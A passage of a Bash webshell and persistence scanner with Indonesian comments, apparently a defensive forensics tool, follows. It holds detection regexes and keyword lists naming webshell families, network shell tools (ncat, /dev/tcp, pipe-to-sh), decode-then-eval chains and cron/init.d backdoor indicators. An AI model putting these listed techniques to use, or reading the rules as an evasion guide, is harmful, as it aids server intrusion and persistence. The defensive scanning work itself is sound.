MEDIUM~php~BACKDOOR_TRIGGER~\$_(GET|POST|REQUEST|COOKIE)\[[^]]{1,60}(pass|key|auth|cmd|shell|exec)[^]]{0,40}\]\s*==?\s*['"][^'"]{2,}~perbandingan parameter rahasia — pintu belakang
MEDIUM~php~DECODE_FUNCS~(gzinflate|gzuncompress|gzdecode)\s*\(~fungsi decompress di skrip web
MEDIUM~php~OBF_MISC~(hex2bin\s*\(|pack\s*\(\s*['"]H\*['"])~hex2bin/pack H* — obfuscasi
MEDIUM~php~UPLOAD_MOVE~move_uploaded_file\s*\(~penanganan upload (triase: pastikan ada validasi ekstensi)
MEDIUM~php~CHMOD777~chmod\s*\([^)]*\b0?777\b~chmod 777 dari skrip web
MEDIUM~php~CURL_URL~curl_(exec|init)\s*\(\s*['"]https?://~curl ke URL hardcoded (downloader?)
MEDIUM~jsp~JSP_CIPHER~(getParameter[^;]{0,80}Cipher|Cipher[^;]{0,80}getParameter|Base64[^;]{0,60}getParameter)~parameter request diteruskan ke Cipher/Base64
MEDIUM~js~JS_VM~vm\.runIn(New)?Context\s*\(|new\s+Function\s*\(~evaluasi kode dinamis di Node (vm/new Function)
MEDIUM~asp~ASP_STREAM~(ADODB\.Stream|BinaryRead|SaveToFile)~ADODB.Stream/BinaryRead pola uploader ASP
MEDIUM~asp~ASP_XMLHTTP~(Microsoft\.XMLHTTP|MSXML2\.ServerXMLHTTP)~komponen downloader ASP
MEDIUM~pypl~PY_YAML~yaml\.load\s*\(~yaml.load tanpa SafeLoader
MEDIUM~pypl~PY_IMPORT~__import__\s*\(~__import__ dinamis
MEDIUM~names~WEBSHELL_NAMES_SOFT~(webshell|backdoor|shellbot)~kata webshell/backdoor/shellbot di kode (bisa komentar plugin security)
LOW~php~FILEPUT_GENERIC~file_put_contents\s*\(~penulisan file (triase)
LOW~php~B64_STANDALONE~(base64_decode|str_rot13)\s*\(~decode sederhana (umum di app sah)
LOW~php~PHPINFO~phpinfo\s*\(~phpinfo() terekspos
LOW~php~SETT~\b(set_time_limit\s*\(\s*0\s*\)|ignore_user_abort\s*\()~set_time_limit(0)/ignore_user_abort — ciri task panjang/webshell
LOW~php~SYMLINK~[^.a-zA-Z0-9_:>]symlink\s*\(@^symlink\s*\(~symlink()
LOW~php~PUTENV~putenv\s*\(~putenv()
LOW~php~FGU_URL~file_get_contents\s*\(\s*['"]https?://~file_get_contents ke URL (umum di API sah)
LOW~php~MAIL~[^.a-zA-Z0-9_:>]mail\s*\(@^mail\s*\(~mail() (bisa spam keluar)
LOW~generic~VAR_INCLUDE~(include|require)(_once)?\s*\(?\s*\$\w~include variabel (triase template engine)

RULES

  # Prefilter: token minimal yang harus ada di file agar masuk detail pass.
  # Sengaja over-inclusive; keputusan akhir tetap oleh aturan di atas.
  PRE_FILTER='eval|assert\(|base64|gzinflate|gzuncompress|gzdecode|str_rot13|preg_replace|create_function|call_user_func|shell_exec|passthru|popen|proc_open|pcntl_exec|system\(|exec\(|include|require|file_put_contents|fwrite|fputs|md5\(|chr\(|hex2bin|pack\(|move_uploaded_file|phpinfo|set_time_limit|ignore_user_abort|chmod\(|symlink\(|putenv|curl_exec|curl_init|curl|wget|file_get_contents|mail\(|\$_(GET|POST|REQUEST|COOKIE|SERVER|FILES|SESSION)|[A-Za-z0-9+/]{300,}|\\x[0-9a-fA-F]{2}|FilesMan|c99shell|r57shell|wso|b374k|IndoXploit|w4ck1ng|AnonGhost|EgY_SpIdEr|jspSpy|AspxSpy|AspSpy|hacktool|webshell|backdoor|shellbot|Runtime|ProcessBuilder|getParameter|ScriptEngine|WSCRIPT|Shell\.Application|ProcessStartInfo|Process\.Start|ADODB|BinaryRead|SaveToFile|XMLHTTP|cmd\.exe|/bin/sh|/bin/bash|os\.system|subprocess|pickle|yaml\.load|__import__|sys\.argv|os\.environ|param\(|ENV\{|ARGV|b64decode|atob\(|child_process|execSync|spawnSync|runInContext|new[[:space:]]+Function|vm\.runIn|ExecuteGlobal|Request\[|dev/tcp|ncat|netcat|\|[[:space:]]*(ba|z)?sh|shell[[:space:]]*=[[:space:]]*True|open\([^)]*\||`'
  return 0
}

# ----------------------------------------------------------------------------
# Keyword persistence — diterapkan HANYA pada bagian AKTIF baris (komentar
# dibuang lebih dulu oleh scan_persist_file/sudoers_active).
#   PK_EXEC   : indikator KUAT -> HIGH (downloader, interpreter, /dev/tcp,
#               /tmp//dev/shm, pipe-to-sh, decode payload). Tanpa escape
#               backslash agar aman utk awk -v dan bash =~.
#   PK_WEAK   : indikator LEMAK (URL telanjang) -> MEDIUM CRON_URL.
#               URL di dalam KOMENTAR tidak dilaporkan (FP man-db diperbaiki).
# ----------------------------------------------------------------------------
PK_EXEC='(curl|wget|ncat|/dev/tcp|base64|python[0-9]? +[-]c|perl +[-]e|php +[-]r|/tmp/|/dev/shm|chmod +777|bash +[-]c|sh +[-]c|[.]sh +[-]|[|] *(ba|z)?sh([[:space:]]|;|&|$))'
# PK_INIT utk skrip init.d: TANPA /tmp//dev/shm — penggunaan /tmp sangat umum
# pada skrip init sah (mktemp, dir socket X11, dll) -> tidak boleh jadi HIGH.
PK_INIT='(curl|wget|ncat|/dev/tcp|base64|python[0-9]? +[-]c|perl +[-]e|php +[-]r|chmod +777|bash +[-]c|sh +[-]c)'
PK_WEAK='https?://'
PK_HTACCESS='(auto_prepend_file|auto_append_file|AddType[[:space:]]+application/x-httpd-php|AddHandler[[:space:]]+application/x-httpd-php|php_flag[[:space:]]+engine[[:space:]]+off)'

# ----------------------------------------------------------------------------
# Helper: buang komentar utk membedakan instruksi AKTIF dari komentar
# ----------------------------------------------------------------------------
strip_shell_comment() {
  # shell: '#' di awal baris atau setelah spasi/tab = komentar.
  # '#' di tengah token (${x#..}, $#, 'literal #', ${x##..}) TIDAK dianggap komentar.
  local s=$1 i n=${#s} c prev
  [[ $s =~ ^[[:space:]]*# ]] && return 1
  for ((i=1; i<n; i++)); do
    c=${s:i:1}
    if [[ $c == '#' ]]; then
      prev=${s:i-1:1}
      if [[ $prev == ' ' || $prev == $'\t' ]]; then
        s=${s:0:i}
        break
      fi
    fi
  done
  [[ -n ${s//[[:space:]]/} ]] || return 1
  printf '%s' "$s"
  return 0
}

sudoers_active() {
  # sudoers: '#' = komentar KECUALI #uid (digit), %#gid (diawali '%', aman), dan
  # direktif #include/#includedir (juga @include/@includedir, #%include).
  local s=$1 i n=${#s} c prev nxt
  if [[ $s =~ ^[[:space:]]*# ]]; then
    [[ $s =~ ^[[:space:]]*#[0-9] || $s =~ ^[[:space:]]*#[@%]?include ]] && { printf '%s' "$s"; return 0; }
    return 1
  fi
  for ((i=1; i<n; i++)); do
    c=${s:i:1}
    if [[ $c == '#' ]]; then
      prev=${s:i-1:1}
      if [[ $prev == ' ' || $prev == $'\t' ]]; then
        nxt=${s:i+1:1}
        [[ $nxt =~ ^[0-9] ]] && continue          # #uid — bukan komentar
        s=${s:0:i}
        break
      fi
    fi
  done
  [[ -n ${s//[[:space:]]/} ]] || return 1
  printf '%s' "$s"
  return 0
}

scan_persist_file() {
  # scan_persist_file ID_HIGH ID_WEAK MODE PATTERN FILE...
  #   MODE=crontab : baris komentar = diawali '#' (crontab tidak punya komentar
  #                  inline; '#' di tengah baris adalah bagian dari command).
  #   MODE=shell   : komentar inline dibuang via strip_shell_comment.
  #   ID_WEAK="-"  = tanpa tingkat lemak (URL telanjang tidak dilaporkan).
  #   PATTERN      = regex ERE indikator kuat (PK_EXEC / PK_INIT).
  # Evaluasi dilakukan pada bagian AKTIF; snippet menampilkan baris asli.
  local idh=$1 idw=$2 mode=$3 pat=$4; shift 4
  local f ln s active
  for f in "$@"; do
    [[ -f $f && -r $f ]] || continue
    ln=0
    while IFS= read -r s || [[ -n $s ]]; do
      (( ln++ ))
      if [[ $mode == crontab ]]; then
        [[ $s =~ ^[[:space:]]*# ]] && continue
        active=$s
      else
        active=$(strip_shell_comment "$s") || continue
      fi
      if [[ $active =~ $pat ]]; then
        case $idh in
          CRON_SUSPICIOUS)   add_finding HIGH persistence "$f" "$ln" "$idh" "$s" \
            "Indikator kuat (curl/wget/ncat//dev/tcp/base64/python -c/perl -e/php -r//tmp//dev/shm/pipe-ke-sh) pada baris AKTIF cron — verifikasi apakah pekerjaan admin yang sah." ;;
          RC_SUSPICIOUS)     add_finding HIGH persistence "$f" "$ln" "$idh" "$s" \
            "Indikator kuat pada baris aktif rc.local — verifikasi apakah pekerjaan admin yang sah." ;;
          INITD_SUSPICIOUS)  add_finding HIGH persistence "$f" "$ln" "$idh" "$s" \
            "Indikator kuat pada baris aktif skrip init.d — verifikasi apakah pekerjaan admin yang sah." ;;
        esac
      elif [[ $idw != "-" && $active =~ $PK_WEAK ]]; then
        add_finding MEDIUM persistence "$f" "$ln" "$idw" "$s" \
          "URL pada baris perintah AKTIF tanpa downloader umum (curl/wget/nc) — konfigurasi perlu ditinjau, bukan otomatis malware. URL di dalam komentar TIDAK dilaporkan."
      fi
    done < "$f"
  done
  return 0
}

# ----------------------------------------------------------------------------
# Heuristik nama file (rel = path relatif dari webroot, tanpa ./
# ----------------------------------------------------------------------------
name_checks() {
  (( DO_HEUR )) || return 0
  local rel=$1 base drel
  base="${rel##*/}"
  drel="${rel,,}"
  # double extension terbalik: image.php.jpg dsb.
  if [[ $drel =~ \.(php[0-9]?|phtml)\.(jpg|jpeg|png|gif|bmp|css|js|txt|pdf|docx?|xlsx?|html?|xml|log|ico)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 DOUBLE_EXT "nama: $base" \
      "Double extension (skrip PHP menyamar sebagai media/dokumen). Cek konten dengan: head -c 200 '$rel'"
  fi
  # image.php / image.asp : skrip setelah ekstensi media
  if [[ $drel =~ \.(jpg|jpeg|png|gif|bmp|pdf|xml|css|js)\.(php[0-9]?|phtml|jsp|jspx|asp|aspx)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 IMG_SCRIPT "nama: $base" \
      "Ekstensi media diikuti ekstensi skrip — pola upload bypass."
  fi
  # dotfile skrip tersembunyi (.x.php)
  if [[ $base =~ ^\.[^./][^/]*\.(php[0-9]?|phtml|jsp|jspx|asp|aspx|py|pl|cgi|sh)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 HIDDEN_SCRIPT "nama: $base" \
      "Skrip tersembunyi (dotfile). Backdoor sering dinamai begini."
  fi
  # nama hash panjang / acuan
  if [[ $base =~ ^[0-9a-f]{16,}\.(php[0-9]?|phtml)$ ]]; then
    add_finding MEDIUM heuristik "$rel" 0 HASH_NAME "nama: $base" \
      "Nama file heksadesimal panjang — khas shell yang di-drop oleh malware."
  fi
  if [[ $base =~ ^[a-z0-9_]{28,}\.(php[0-9]?|phtml)$ ]]; then
    add_finding MEDIUM heuristik "$rel" 0 LONG_NAME "nama: $base" \
      "Nama file acak panjang — perlu triase manual."
  fi
  # skrip di direktori upload/media (nama direktori harus lowercase — hindari FP
  # dari namespace PHP berkapital seperti App/Files/Image milik framework).
  # Carve-out: manifest aset resmi WP (*.asset.php, *-manifest.php, *-packages.php)
  if [[ $rel =~ (^|/)(uploads?|files?|media|images?|img|assets|attachments|gallery|tmp|temp)/ && $drel =~ \.(php[0-9]?|phtml|jsp|jspx|asp|aspx|py|pl|cgi)$ ]] \
     && [[ ! $base =~ (\.(asset|deps)\.php|-manifest\.php|-packages\.php)$ ]]; then
    add_finding HIGH heuristik "$rel" 0 UPLOAD_DIR_SCRIPT "nama: $base" \
      "Skrip di dalam direktori upload/media — seharusnya tidak ada."
  fi
  # backup file skrip terekspos
  if [[ $drel =~ \.(php[0-9]?|phtml|jsp|asp|aspx|py|pl)\.(bak|old|orig|save|swp|swo|dist)$ ]]; then
    add_finding MEDIUM heuristik "$rel" 0 BACKUP_SCRIPT "nama: $base" \
      "Backup skrip bisa diakses publik — bocor source code."
  fi
  # dotfile lain (listing INFO, kecuali whitelist)
  if (( DOTCOUNT < 50 )) && [[ $base == .* && $base != "." && $base != ".." ]]; then
    case "$base" in
      .htaccess|.user.ini|.gitignore|.gitattributes|.ftpquota|.DS_Store|.env) ;;
      *) add_finding INFO heuristik "$rel" 0 DOTFILE "nama: $base" \
           "Dotfile di webroot (triase cepat apakah dikenal)."; DOTCOUNT=$((DOTCOUNT+1)) ;;
    esac
  fi
  return 0
}

# ----------------------------------------------------------------------------
# Pemeriksaan khusus webroot: .htaccess/.user.ini, .env, .git, poliglot, recent
# ----------------------------------------------------------------------------
webroot_extras() {
  local root=$1
  # .htaccess / .user.ini tampering
  if (( DO_HEUR )); then
    while IFS= read -r -d '' f; do
      local rel=${f#./}
      mapfile -t HITS < <(grep -H -E -i -n -a -- "$PK_HTACCESS" "$f" 2>>"$ERRLOG")
      local h p ln snip rest
      for h in "${HITS[@]}"; do
        p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
        [[ $ln =~ ^[0-9]+$ ]] || { ln=0; snip=$rest; }
        add_finding HIGH htaccess "${root}/${p#./}" "$ln" HTACCESS_TAMPER "$snip" \
          "auto_prepend_file/AddType php di .htaccess/.user.ini — teknik persistence PHP umum."
      done
    done < <(find . -maxdepth 6 \( -name .htaccess -o -name .user.ini \) -type f -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG")
  fi
  # .env terekspos di webroot
  if (( DO_HEUR )); then
    while IFS= read -r -d '' f; do
      add_finding MEDIUM heuristik "${root}/${f#./}" 0 ENV_FILE "nama: ${f##*/}" \
        "File .env di webroot berisi kredensial — pastikan ditolak oleh webserver."
    done < <(find . -maxdepth 3 -name .env -type f -print0 2>>"$ERRLOG")
  fi
  # direktori .git terekspos
  if (( DO_HEUR )) && [[ -d .git ]]; then
    add_finding MEDIUM heuristik "${root}/.git" 0 GIT_EXPOSED "direktori .git" \
      "Direktori .git bisa diakses dari webroot — seluruh source bisa diunduh."
  fi
  # poliglot: image berisi kode PHP
  if (( DO_HEUR )); then
    local imgfile
    while IFS= read -r -d '' imgfile; do
      add_finding HIGH heuristik "${root}/${imgfile#./}" 0 PHP_IN_IMAGE "header: <?php di file media" \
        "Kode PHP ditemukan di dalam file gambar/PDF — poliglot upload."
    done < <(find . -type f \( -iname '*.jpg' -o -iname '*.jpeg' -o -iname '*.png' -o -iname '*.gif' -o -iname '*.bmp' -o -iname '*.webp' -o -iname '*.pdf' \) -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" | xargs -0 -r grep -l -Z -a -E -- '<\?php|<\?=' 2>>"$ERRLOG")
    # GIF89a di file PHP (poliglot terbalik) — hanya di awal baris pertama,
    # bukan kemunculan "GIF89a" di tabel MIME kode sah (mis. sniffing library)
    while IFS= read -r -d '' imgfile; do
      add_finding HIGH heuristik "${root}/${imgfile#./}" 0 POLYGLOT_HEADER "header: GIF89a di file PHP" \
        "File .php diawali magic byte GIF — menyamar sebagai gambar."
    done < <(find . -type f \( -iname '*.php' -o -iname '*.phtml' \) -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" | xargs -0 -r grep -l -Z -a -E -- '^[[:space:]]{0,4}(GIF89a|GIF87a)' 2>>"$ERRLOG")
  fi
  # file web yang baru dimodifikasi
  if (( DO_HEUR )) && [[ "$RECENT_DAYS" =~ ^[0-9]+$ ]] && (( RECENT_DAYS > 0 )); then
    while IFS= read -r -d '' f; do
      (( RECENTCOUNT >= 60 )) && break
      local rel=${f#./} mtime
      mtime=$(stat -c '%y' "$f" 2>/dev/null | cut -d'.' -f1)
      add_finding INFO heuristik "${root}/${rel}" 0 RECENT_FILES "mtime: $mtime" \
        "Skrip web dimodifikasi ${RECENT_DAYS} hari terakhir (triase: apakah sesuai deployment?)."
      RECENTCOUNT=$((RECENTCOUNT+1))
    done < <(find . -type f \( -name '*.php' -o -name '*.phtml' -o -name '*.jsp' -o -name '*.jspx' -o -name '*.asp' -o -name '*.aspx' -o -name '*.py' -o -name '*.pl' -o -name '.htaccess' \) -size -"${MAX_FILE_MB}M" -newermt "${RECENT_DAYS} days ago" -print0 2>>"$ERRLOG")
  fi
  return 0
}

# ----------------------------------------------------------------------------
# Lapisan multiline (flatline): pola lintas-baris utk evasi whitespace/newline
# ----------------------------------------------------------------------------
flatline_scan() {
  local root=$1
  [[ -s "$SUSALL" ]] || return 0
  local f snip
  local FL_EXEC_INPUT='(eval|assert|system|shell_exec|passthru|exec|popen|proc_open)\s*\(.{0,48}\$_(GET|POST|REQUEST|COOKIE|FILES|SERVER)'
  local FL_DECODE_EXEC='(base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin|atob)\s*\(.{0,48}(eval|assert|system|exec|shell_exec|passthru|proc_open)\s*\('
  while IFS= read -r -d '' f; do
    [[ -n "${CRITLINK[$f]:-}" ]] && continue   # sudah tertangkap dlm satu baris
    if snip=$(LC_ALL=C tr '\n\r' '  ' < "$f" 2>>"$ERRLOG" | grep -oE -m1 -- "$FL_EXEC_INPUT"); then
      add_finding CRITICAL php "${root}/${f#./}" 0 MULTILINE_EXEC_INPUT "${snip:0:180}" \
        "Eksekusi + input HTTP dipisah baris (evasi inspeksi satu-baris) — RCE."
    fi
    if snip=$(LC_ALL=C tr '\n\r' '  ' < "$f" 2>>"$ERRLOG" | grep -oE -m1 -- "$FL_DECODE_EXEC"); then
      add_finding CRITICAL php "${root}/${f#./}" 0 MULTILINE_DECODE_EXEC "${snip:0:180}" \
        "Rantai decode -> eksekusi dipisah baris — payload tersembunyi."
    fi
  done < "$SUSALL"
  return 0
}

# ----------------------------------------------------------------------------
# Eksekusi backtick operator: hanya bermakna di file PHP (di shell script,
# backtick adalah sintaks normal; di JS adalah template literal)
# ----------------------------------------------------------------------------
backtick_scan() {
  local root=$1
  [[ -s "$SUSALL" ]] || return 0
  local f h p ln snip rest
  local BT_IN='`[^`]{0,80}\$_(GET|POST|REQUEST|COOKIE|FILES)'
  local BT_VR='`[^`]{0,80}\$\w+'
  while IFS= read -r -d '' f; do
    grep -aq -- '<?php' "$f" 2>>"$ERRLOG" || continue
    mapfile -t HITS < <(grep -H -E -i -n -a -- "$BT_IN" "$f" 2>>"$ERRLOG")
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      [[ $ln =~ ^[0-9]+$ ]] || { ln=0; snip=$rest; }
      [[ $snip =~ ^[[:space:]]*(\*|//|#) ]] && continue   # baris komentar/PHPDoc
      add_finding CRITICAL php "${root}/${f#./}" "$ln" BACKTICK_INPUT "$snip" \
        "Eksekusi backtick dengan input HTTP (setara shell_exec) — RCE."
      CRITLINK[${f}]=1
    done
    mapfile -t HITS < <(grep -H -E -i -n -a -- "$BT_VR" "$f" 2>>"$ERRLOG")
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
      [[ $ln =~ ^[0-9]+$ ]] || { ln=0; snip=$rest; }
      [[ $snip =~ ^[[:space:]]*(\*|//|#) ]] && continue   # baris komentar/PHPDoc
      add_finding MEDIUM php "${root}/${f#./}" "$ln" BACKTICK_VAR "$snip" \
        "Eksekusi backtick dengan variabel (triase: shell exec)."
    done
  done < <(xargs -0 -r grep -lZ -E -i -a -e '`' < "$SUSALL" 2>>"$ERRLOG")
  return 0
}

# ----------------------------------------------------------------------------
# Korelasi kontekstual: gabungan indikator per-file (input/decode/eksekusi/tulis)
# Fungsi berisiko saja ≠ malware; kombinasi yang menaikkan risiko.
# ----------------------------------------------------------------------------
correlate_root() {
  local root=$1
  [[ -s "$SUSALL" ]] || return 0
  local -A S_E=() S_I=() S_D=() S_W=() S_ALL=()
  local f vendor sev note rule
  local PAT_CE1='[^.a-zA-Z0-9_:>](eval|assert|system|shell_exec|passthru|exec|popen|proc_open)\s*\(|Runtime\s*\.\s*getRuntime|Process\.Start|child_process|os\.system|subprocess\.'
  local PAT_CE2='^(eval|assert|system|shell_exec|passthru|exec|popen|proc_open)\s*\('
  local PAT_CI='\$_(GET|POST|REQUEST|COOKIE|FILES)|request\.getParameter|Request\[|Request\(|\bparam\(|sys\.argv|os\.environ|req\.(body|query|params)|\bargv\b'
  local PAT_CD='base64_decode|gzinflate|gzuncompress|str_rot13|hex2bin|atob\(|b64decode'
  local PAT_CW='file_put_contents|fwrite|fputs|move_uploaded_file|SaveToFile|writeFileSync'
  while IFS= read -r -d '' f; do S_E["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CE1" < "$SUSALL" 2>>"$ERRLOG"; xargs -0 -r grep -lZ -E -i -a -- "$PAT_CE2" < "$SUSALL" 2>>"$ERRLOG")
  while IFS= read -r -d '' f; do S_I["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CI" < "$SUSALL" 2>>"$ERRLOG")
  while IFS= read -r -d '' f; do S_D["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CD" < "$SUSALL" 2>>"$ERRLOG")
  while IFS= read -r -d '' f; do S_W["$f"]=1; S_ALL["$f"]=1; done < <(xargs -0 -r grep -lZ -E -i -a -- "$PAT_CW" < "$SUSALL" 2>>"$ERRLOG")
  for f in "${!S_ALL[@]}"; do
    [[ -n "${CRITLINK[$f]:-}" ]] && continue   # CRIT input-linked sudah ada -> korelasi redundan
    # lewati bundle/minified/vendor: hampir selalu kode upstream, bukan hasil suntikan
    [[ $f =~ (/vendor/|/node_modules/|/js/dist/|/build/|\.min\.(js|mjs|cjs)$) ]] && continue
    local fsz; fsz=$(stat -c%s "${root}/${f#./}" 2>/dev/null || echo 0)
    (( fsz > 524288 )) && continue             # >512KB = bundel aset
    local e=${S_E[$f]:-0} i=${S_I[$f]:-0} dd=${S_D[$f]:-0} w=${S_W[$f]:-0}
    rule=""; sev=HIGH; note=""
    if (( e && i && dd )); then
      rule=CORR_FULL; sev=HIGH; note="Input + decoding + eksekusi dalam satu file — kombinasi layak triase serius (bisa pustaka sah); verifikasi manual."
    elif (( e && dd )); then
      rule=CORR_EXEC_DECODE; sev=HIGH; note="Eksekusi + decoding dalam satu file — payload terenkode berpotensi dijalankan."
    elif (( e && i )); then
      rule=CORR_EXEC_INPUT; sev=HIGH; note="Fungsi eksekusi + token input HTTP dalam satu file — korelasi lintas baris perlu ditinjau."
    elif (( w && dd )); then
      rule=CORR_WRITE_DECODE; sev=MEDIUM; note="Penulisan file + decoding dalam satu file — tinjau (dropper mungkin; umum di admin CMS)."
    elif (( w && i )); then
      rule=CORR_WRITE_INPUT; sev=MEDIUM; note="Penulisan file + token input dalam satu file — tinjau (umum di form admin CMS)."
    else
      continue
    fi
    vendor=0
    [[ $f == */vendor/* || $f == */node_modules/* ]] && { vendor=1; sev=MEDIUM; }
    add_finding "$sev" korrelasi "${root}/${f#./}" 0 "$rule" "indikator: exec=$e input=$i decode=$dd write=$w" "$note"
  done
  return 0
}

# ----------------------------------------------------------------------------
# Scan satu webroot: find -> prefilter -> nama -> aturan -> flatline -> korelasi
# ----------------------------------------------------------------------------
scan_root() {
  local root=$1 idx=$2
  hdr "Scan webroot: $root"
  if [[ ! -d "$root" ]]; then
    warn "Webroot tidak ada, dilewati: $root"
    return 0
  fi
  pushd "$root" >/dev/null 2>&1 || { warn "Tidak bisa masuk: $root"; return 0; }

  # 1) Daftar kandidat file skrip web
  : > "$FILES_LIST"
  find . -type d \( -name .git -o -name node_modules -o -name .svn \) -prune -o \
       -type f \( -name '*.php' -o -name '*.php3' -o -name '*.php4' -o -name '*.php5' -o -name '*.php7' -o -name '*.phtml' -o -name '*.pht' -o -name '*.inc' \
        -o -name '*.jsp' -o -name '*.jspx' -o -name '*.asp' -o -name '*.aspx' -o -name '*.ascx' -o -name '*.ashx' -o -name '*.asa' -o -name '*.cer' \
        -o -name '*.py' -o -name '*.pl' -o -name '*.cgi' -o -name '*.sh' \
        -o -name '*.js' -o -name '*.mjs' -o -name '*.cjs' \) \
       -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" > "$FILES_LIST"
  local nfiles
  nfiles=$(tr '\0' '\n' < "$FILES_LIST" | grep -c . || true)
  FILES_TOTAL=$((FILES_TOTAL + nfiles))
  okm "Kandidat file skrip: $nfiles"

  # 2) Daftar semua file utk heuristik nama (bukan hanya ekstensi skrip)
  : > "${ALLLIST}"
  find . -type d \( -name .git -o -name node_modules -o -name .svn \) -prune -o \
       -type f -size -"${MAX_FILE_MB}M" -print0 2>>"$ERRLOG" > "$ALLLIST"

  # 3) Prefilter keyword -> file tersangka (daftar NUL utk xargs -0)
  : > "$SUSALL"
  if [[ -s "$FILES_LIST" ]]; then
    xargs -0 -r grep -l -E -i -a -- "$PRE_FILTER" < "$FILES_LIST" 2>>"$ERRLOG" \
      | sort -u | tr '\n' '\0' > "$SUSALL" || true
  fi
  local nsus
  nsus=$(tr '\0' '\n' < "$SUSALL" | grep -c . || true)
  okm "File tersangka (prefilter keyword): $nsus"

  # 4) Heuristik nama pada SEMUA file
  if (( DO_HEUR )); then
    while IFS= read -r -d '' f; do
      name_checks "${f#./}"
    done < "$ALLLIST"
    webroot_extras "$root"
  fi

  # 5) Terapkan aturan pada file tersangka
  declare -gA CRITLINK=()   # file dgn temuan CRIT terhubung-input (supresi dup korelasi/flatline)
  if [[ -s "$SUSALL" ]]; then
    local i rule re hits h p ln snip sev
    # aturan triase kelas-tinggi ini sering false positive di kode dependency;
    # di bawah /vendor/ atau /node_modules/ sev HIGH diturunkan ke MEDIUM
    local VENDOR_SOFT=" SYSTEM_STANDALONE EXEC_STANDALONE SHELLFUNCS DROPPER DECODE_FUNCS OBF_MISC CHAIN_CHR "
    local CRIT_LINKED=" EVAL_INPUT ASSERT_INPUT SUPERGLOBAL_CALL VARFUNC_INPUT CMD_INPUT INCLUDE_INPUT WRITE_INPUT UPLOAD_INPUT CALLUSER_RCE DECODE_INPUT EVAL_DECODE_CHAIN BACKTICK_INPUT JS_EXEC_INPUT ASPX_PROC_REQ "
    local repat extcat
    for i in "${!RULE_ID[@]}"; do
      rule=${RULE_ID[$i]}; re=${RULE_RE[$i]}
      # satu aturan boleh berisi beberapa pola dipisah '@' (mis. kelas + awal-baris)
      IFS='@' read -ra REPAT <<< "$re"
      for repat in "${REPAT[@]}"; do
        HITS=()
        mapfile -t HITS < <(xargs -0 -r grep -H -E -i -n -a -- "$repat" < "$SUSALL" 2>>"$ERRLOG")
        for h in "${HITS[@]}"; do
          p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
          if [[ ! $ln =~ ^[0-9]+$ ]]; then ln=0; snip=$rest; fi
          # scoping bahasa: aturan kategori bahasa hanya utk ekstensi yang cocok
          case "$p" in
            *.js|*.mjs|*.cjs)        extcat=js ;;
            *.jsp|*.jspx)            extcat=jsp ;;
            *.asp|*.aspx|*.ascx|*.ashx|*.asa|*.cer) extcat=asp ;;
            *.py)                    extcat=pypl ;;
            *.pl|*.cgi)              extcat=pypl ;;
            *)                       extcat=php ;;
          esac
          case "${RULE_CAT[$i]}" in
            php|jsp|asp|pypl|js) [[ "$extcat" == "${RULE_CAT[$i]}" ]] || continue ;;
          esac
          sev=${RULE_SEV[$i]}
          if [[ $sev == HIGH && $VENDOR_SOFT == *" $rule "* && $p == */vendor/* || $sev == HIGH && $VENDOR_SOFT == *" $rule "* && $p == */node_modules/* ]]; then
            sev=MEDIUM
          fi
          [[ $sev == CRITICAL && $CRIT_LINKED == *" $rule "* ]] && CRITLINK[$p]=1
          add_finding "$sev" "${RULE_CAT[$i]}" "${root}/${p#./}" "$ln" "$rule" "$snip" "${RULE_NOTE[$i]}"
        done
      done
    done
  fi

  # 6) Eksekusi backtick (scope PHP)
  backtick_scan "$root"

  # 7) Lapisan multiline (flatline) utk variasi lintas-baris
  flatline_scan "$root"

  # 8) Korelasi kontekstual lintas-indikator per file
  correlate_root "$root"

  popd >/dev/null 2>&1 || true
  return 0
}

# ----------------------------------------------------------------------------
# Pemeriksaan persistence DFIR (semua via $SYSROOT supaya bisa cek image mount)
# ----------------------------------------------------------------------------
pfile() { local p="$1"; if [[ "$SYSROOT" == "/" ]]; then printf '%s' "$p"; else printf '%s%s' "$SYSROOT" "$p"; fi; }

persist_cron() {
  hdr "Persistence: cron"
  local d cf
  local candtab=() candsh=()
  # format crontab (baris: jadwal + command; '#' inline adalah bagian command)
  for d in /etc/crontab /etc/cron.d /var/spool/cron /var/spool/cron/crontabs; do
    while IFS= read -r -d '' cf; do candtab+=("$cf"); done < <(find "$(pfile "$d")" -maxdepth 1 -type f -print0 2>>"$ERRLOG")
  done
  # skrip shell run-parts (komentar inline diabaikan)
  for d in /etc/cron.hourly /etc/cron.daily /etc/cron.weekly /etc/cron.monthly; do
    while IFS= read -r -d '' cf; do candsh+=("$cf"); done < <(find "$(pfile "$d")" -maxdepth 1 -type f -print0 2>>"$ERRLOG")
  done
  # HANYA baris AKTIF dinilai (komentar dibuang):
  #   indikator kuat (curl/wget/ncat//dev/tcp/base64/interpreter//tmp//dev/shm/pipe-sh) -> HIGH
  #   URL telanjang pada baris aktif -> MEDIUM (URL di komentar TIDAK dilaporkan)
  scan_persist_file CRON_SUSPICIOUS CRON_URL crontab "$PK_EXEC" "${candtab[@]}"
  scan_persist_file CRON_SUSPICIOUS CRON_URL shell "$PK_EXEC" "${candsh[@]}"
  # @reboot -> MEDIUM (baris aktif saja)
  local f h p ln snip rest
  for f in "${candtab[@]}" "${candsh[@]}"; do
    [[ -f "$f" ]] || continue
    mapfile -t HITS < <(grep -H -n -E -- '@reboot' -- "$f" 2>>"$ERRLOG")
    for h in "${HITS[@]}"; do
      p=${h%%:*}; rest=${h#*:}; ln=${rest%%:*}; snip=${rest#*:}
